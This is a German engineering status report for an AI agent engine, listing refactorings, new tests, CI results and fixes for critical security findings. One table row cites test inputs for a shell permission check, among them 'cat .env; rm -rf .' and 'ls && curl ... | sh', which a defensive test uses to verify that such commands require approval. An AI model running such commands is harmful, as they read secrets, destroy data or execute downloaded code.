## Anhang B – Bewertungsmaßstab

- **P0:** akute Sicherheitslücke, Datenverlust oder Korruption; sofort beheben.
- **P1:** hohes Risiko für Fehlverhalten, Dateninkonsistenz, Kosten oder
  Nichtverfügbarkeit; im nächsten Sprint beheben.
- **P2:** Wartbarkeit, Performance, Hygiene; mittelfristig einplanen.

Die Einstufung ist eine technische Einschätzung, keine Freigabe. Bei
widersprüchlichen Produktanforderungen (z. B. „standalone engine bewusst ohne
Permissions“) muss die Priorität angepasst werden.

---

## 13. Umsetzungsstand Phase 1/2 (2026-12-05)

Die folgenden Punkte aus §11 wurden am 2026-12-05 umgesetzt. Der
Engine-Kern wurde dabei nicht auf einen Schlag umgebaut, sondern in kleinen,
jeweils testbaren Schritten.

### 13.1 Umgesetzt

| Bereich | Umsetzung | Beleg |
|---|---|---|
| EngineResult | Record → sealed Interface mit `Completed`, `Failed`, `Paused`, `Cancelled`, `Busy`; `approvalUrl` wird jetzt tatsächlich geführt | `core/model/EngineResult.java` |
| Agentprofil | `temperature`/`topP` als optionale Felder; `ContextBuilder` reicht sie in `GenerationOptions` durch | `runtime/context/AgentProfile.java`, `ContextBuilder.java` |
| Agentconfig | `resolveAgentConfig` ersetzt vorhandene Einträge (Reload statt „first wins“) | `runtime/QocEngine.java` |
| Turn-Persistenz | `TurnPersistence` kapselt User-/Assistant-/Synthetic-Nachrichten; nur der jeweilige Schritt-Text wird gespeichert | `runtime/execution/TurnPersistence.java` |
| Workflow-Kontext | `Object` → `WorkflowStepContext`; `WorkflowContext` implementiert das Interface | `runtime/workflow/WorkflowStepContext.java` |
| Prepare-API | `ContextBuilder.PrepareRequest` als zusammenhängender Request; die Alt-Overloads bleiben kompatibel | `runtime/context/ContextBuilder.java` |
| Claims | Nur noch ein Release im äußeren `finally`; frühe Returns geben den Claim nicht mehr separat frei | `runtime/QocEngine.java` |
| Fehlerklassifikation | `Defect`/`IllegalArgumentException`/`IllegalStateException` sind nicht retryable; `Aborted` liefert `cancelled()` | `runtime/QocEngine.java` |
| Recovery | `recover` nutzt `isActive` (inkl. direkter Ausführungen); Journal-Fehler werden fail-closed behandelt | `runtime/QocEngine.java` |
| Session-Move | SQL-Upsert aktualisiert `directory`, `project_id`, `workspace_id` | `adapter/sql/AbstractJdbcSessions.java` |
| MCP-stdio | Handshake und Calls sind serialisiert; Antworten werden über die JSON-RPC-ID korreliert; Teilzeilen/Notifications werden übersprungen | `runtime/tool/mcp/McpStdioClient.java`, `McpJsonRpc.java` |
| Read-Tool | harte Eingabegrenze (10 MB) vor dem Materialisieren der Datei | `runtime/tool/fs/ReadTool.java` |
| ToolRuntime | Cache-Lookup erst nach der aktuellen Permission-Entscheidung | `runtime/tool/runtime/ToolRuntime.java` |
| Compaction | Lock pro Session statt prozessweit; Ergebnisse werden geloggt | `runtime/compaction/Compaction.java`, `runtime/QocEngine.java` |
| Streaming-Vorbereitung | `Step` veröffentlicht Events während des Stream-Konsums statt erst nach `toList()` | `runtime/step/Step.java` |
| JSON-Codec | Reflection-Metadaten, Opaque-Methoden, Sealed-Subtypes und Record-Konstruktoren werden gecacht | `core/event/ContractCodec.java` |
| Wildcards | kompilierte Patterns werden gecacht (mit Größenlimit) | `core/pattern/Wildcard.java` |
| IDs | gemeinsame `SecureRandom`-Quelle statt 13 neuer Instanzen | `core/model/SecureIds.java` |
| HTTP-Client | `SystemOneHttpClient` cached `HttpClient` pro URL/Timeout | `runtime/provider/client/SystemOneHttpClient.java` |
| Retrieval | BM25-Korpus ist auf 2.000 Kandidaten begrenzt; `topK <= 0` wird normalisiert | `runtime/memory/RetrievalService.java` |
| Conversation-Folding | echte Zeilenumbrüche statt Literal `\n` | `runtime/context/ConversationFolding.java` |
| Verify-on-Stop | Feedback wird als `SyntheticMessage` persistiert und ist im nächsten Modellcall sichtbar | `runtime/QocEngine.java`, `TurnPersistence.java` |
| Permission-YAML | `SafeConstructor`, Fehler werden geloggt, unbekannter Effect → `DENY` | `runtime/context/PermissionDefaultsLoader.java` |
| Webhook | Payload wird mit dem Engine-JSON-Encoder gebaut (Quotes/Newlines sicher) | `runtime/resilience/WebhookAlerter.java` |
| Dead Code | Sandbox-Paket, SSH/RemoteTool/RemoteShell, MemoryImporter/StalenessChecker/ExtractionService, CompactionStrategies entfernt; `sshd`-Dependencies entfernt | `engine/pom.xml`, gelöschte Klassen |
| Dependencies | `engine`-POM von `sshd-core`/`sshd-sftp` befreit | `engine/pom.xml` |

**Neue/angepasste Tests:**

- `EngineResultTest` (sealed Zustände, `approvalUrl`)
- `ContextBuilderTest` (Temperatur/Top-P)
- `QocEngineTest` (Reload-Semantik, Recovery)
- `QocEngineWorkflowModeTest` (`WorkflowStepContext`)
- `TurnPersistenceTest` (nur Schritt-Text, Synthetic-Feedback)
- `McpStdioClientTest` (ID-Korrelation, parallele Calls, Notifications)

### 13.2 Bewusst nicht in diesem Schritt umgesetzt

| Punkt | Grund | Nächster Schritt |
|---|---|---|
| Vollständige Zerlegung von `runPrompt` in eigene Klassen | Die Methode ist eng mit Claim-, Persistence- und Compaction-Zustand verwoben; ein Big-Bang-Split wäre riskanter als der inkrementelle Weg. `TurnPersistence` und `PrepareRequest` sind die ersten Nahtstellen. | Nächste Iteration: `TurnLoop`, `ResilienceLoop`, `CompactionCoordinator` |
| `DefaultNodeDispatcher` (2.857 Zeilen) aufteilen | Sehr große, aber funktional stabile Klasse; ein Split ohne separates Testnetz wäre riskant. | Handler-Familien als eigene Klassen + Registry |
| A2A in ein eigenes Addon verschieben | A2A wird vom Host aktiv genutzt; ein Modul-Split braucht neue POM-/Native-Konfiguration. | `engine-addon-a2a` mit ServiceLoader/Reflection-Config |
| Echtes HTTP-/LangChain-Streaming | `Step` ist jetzt vorbereitet, aber `SseReader` und die Provider-Adapter puffern weiterhin. | `SseReader.stream` + lazy Adapter + UI-E2E |
| `MemoryStores`/`SqlStores`/`SqliteStores`/`ToolFactory` löschen | Sie sind öffentliche Komfort-Factories und werden von Tests/Addons genutzt; ein Löschen wäre eine unnötige API-Breakage. | Als Test-Utilities markieren oder in Addon-Tests verschieben |
| `Coordinator`-Exception-Pfad | Der QocEngine-Standard nutzt einen No-op-Runner; der Pfad ist für Hosts relevant, aber nicht Teil des aktuellen Testflusses. | `try/finally` + Host-Test |

### 13.3 Verifikation

```text
./scripts/ci.sh                     → CI gate passed
Maven verify (alle Module)          → grün
Documentation check                 → 246 Markdown-Dateien, grün
Test inventory                      → 350 Dateien / 1.939 Tests
Engine JaCoCo                       → 81,12 % Instructions
```

Die Engine-Tests umfassen nach der Bereinigung 1.283 Tests (0 Failures,
9 skipped); Workflow-Runner 471 (0 Failures, 3 skipped); Quarkus 178
(0 Failures, 23 skipped).

### 13.4 P0-Status

| P0-Fund | Status | Umsetzung/Test |
|---|---|---|
| P0-1 Shell-Allowlist per Substring | **behoben** | Substring-Allow-Regeln aus `ContextBuilder.leastPrivilegeDefaults` entfernt; jeder Shell-Befehl ist im Least-Privilege-Modus `ASK`. `LeastPrivilegeDefaultsTest` prüft `ls`, `cat`, `git status`, `cat .env; rm -rf .` und `ls && curl ... | sh` → alle `ASK`. |
| P0-2 Claim-Double-Release | **behoben** | Nur noch ein `release` im äußeren `finally`; frühe Returns releaseen nicht mehr separat. `QocEngineTest.runPromptWithoutProviderQueuesPromptAndStoresIt` prüft, dass der Claim nach dem Turn frei ist. |
| P0-3 Jede `RuntimeException` retryable | **behoben** | `Defect`/`IllegalArgumentException`/`IllegalStateException` → `retryable=false`; `Aborted` → `cancelled()`. `QocEngineTest.programmaticFailuresAreNotRetryable` deckt den Provider-Fehlerpfad ab. |
| P0-4 `read` lädt ganze Datei | **behoben** | Harte 10-MB-Eingabegrenze vor `FileSystem.read`. `ReadToolLimitTest` prüft, dass eine übergroße Datei abgelehnt wird, ohne `read` aufzurufen. |
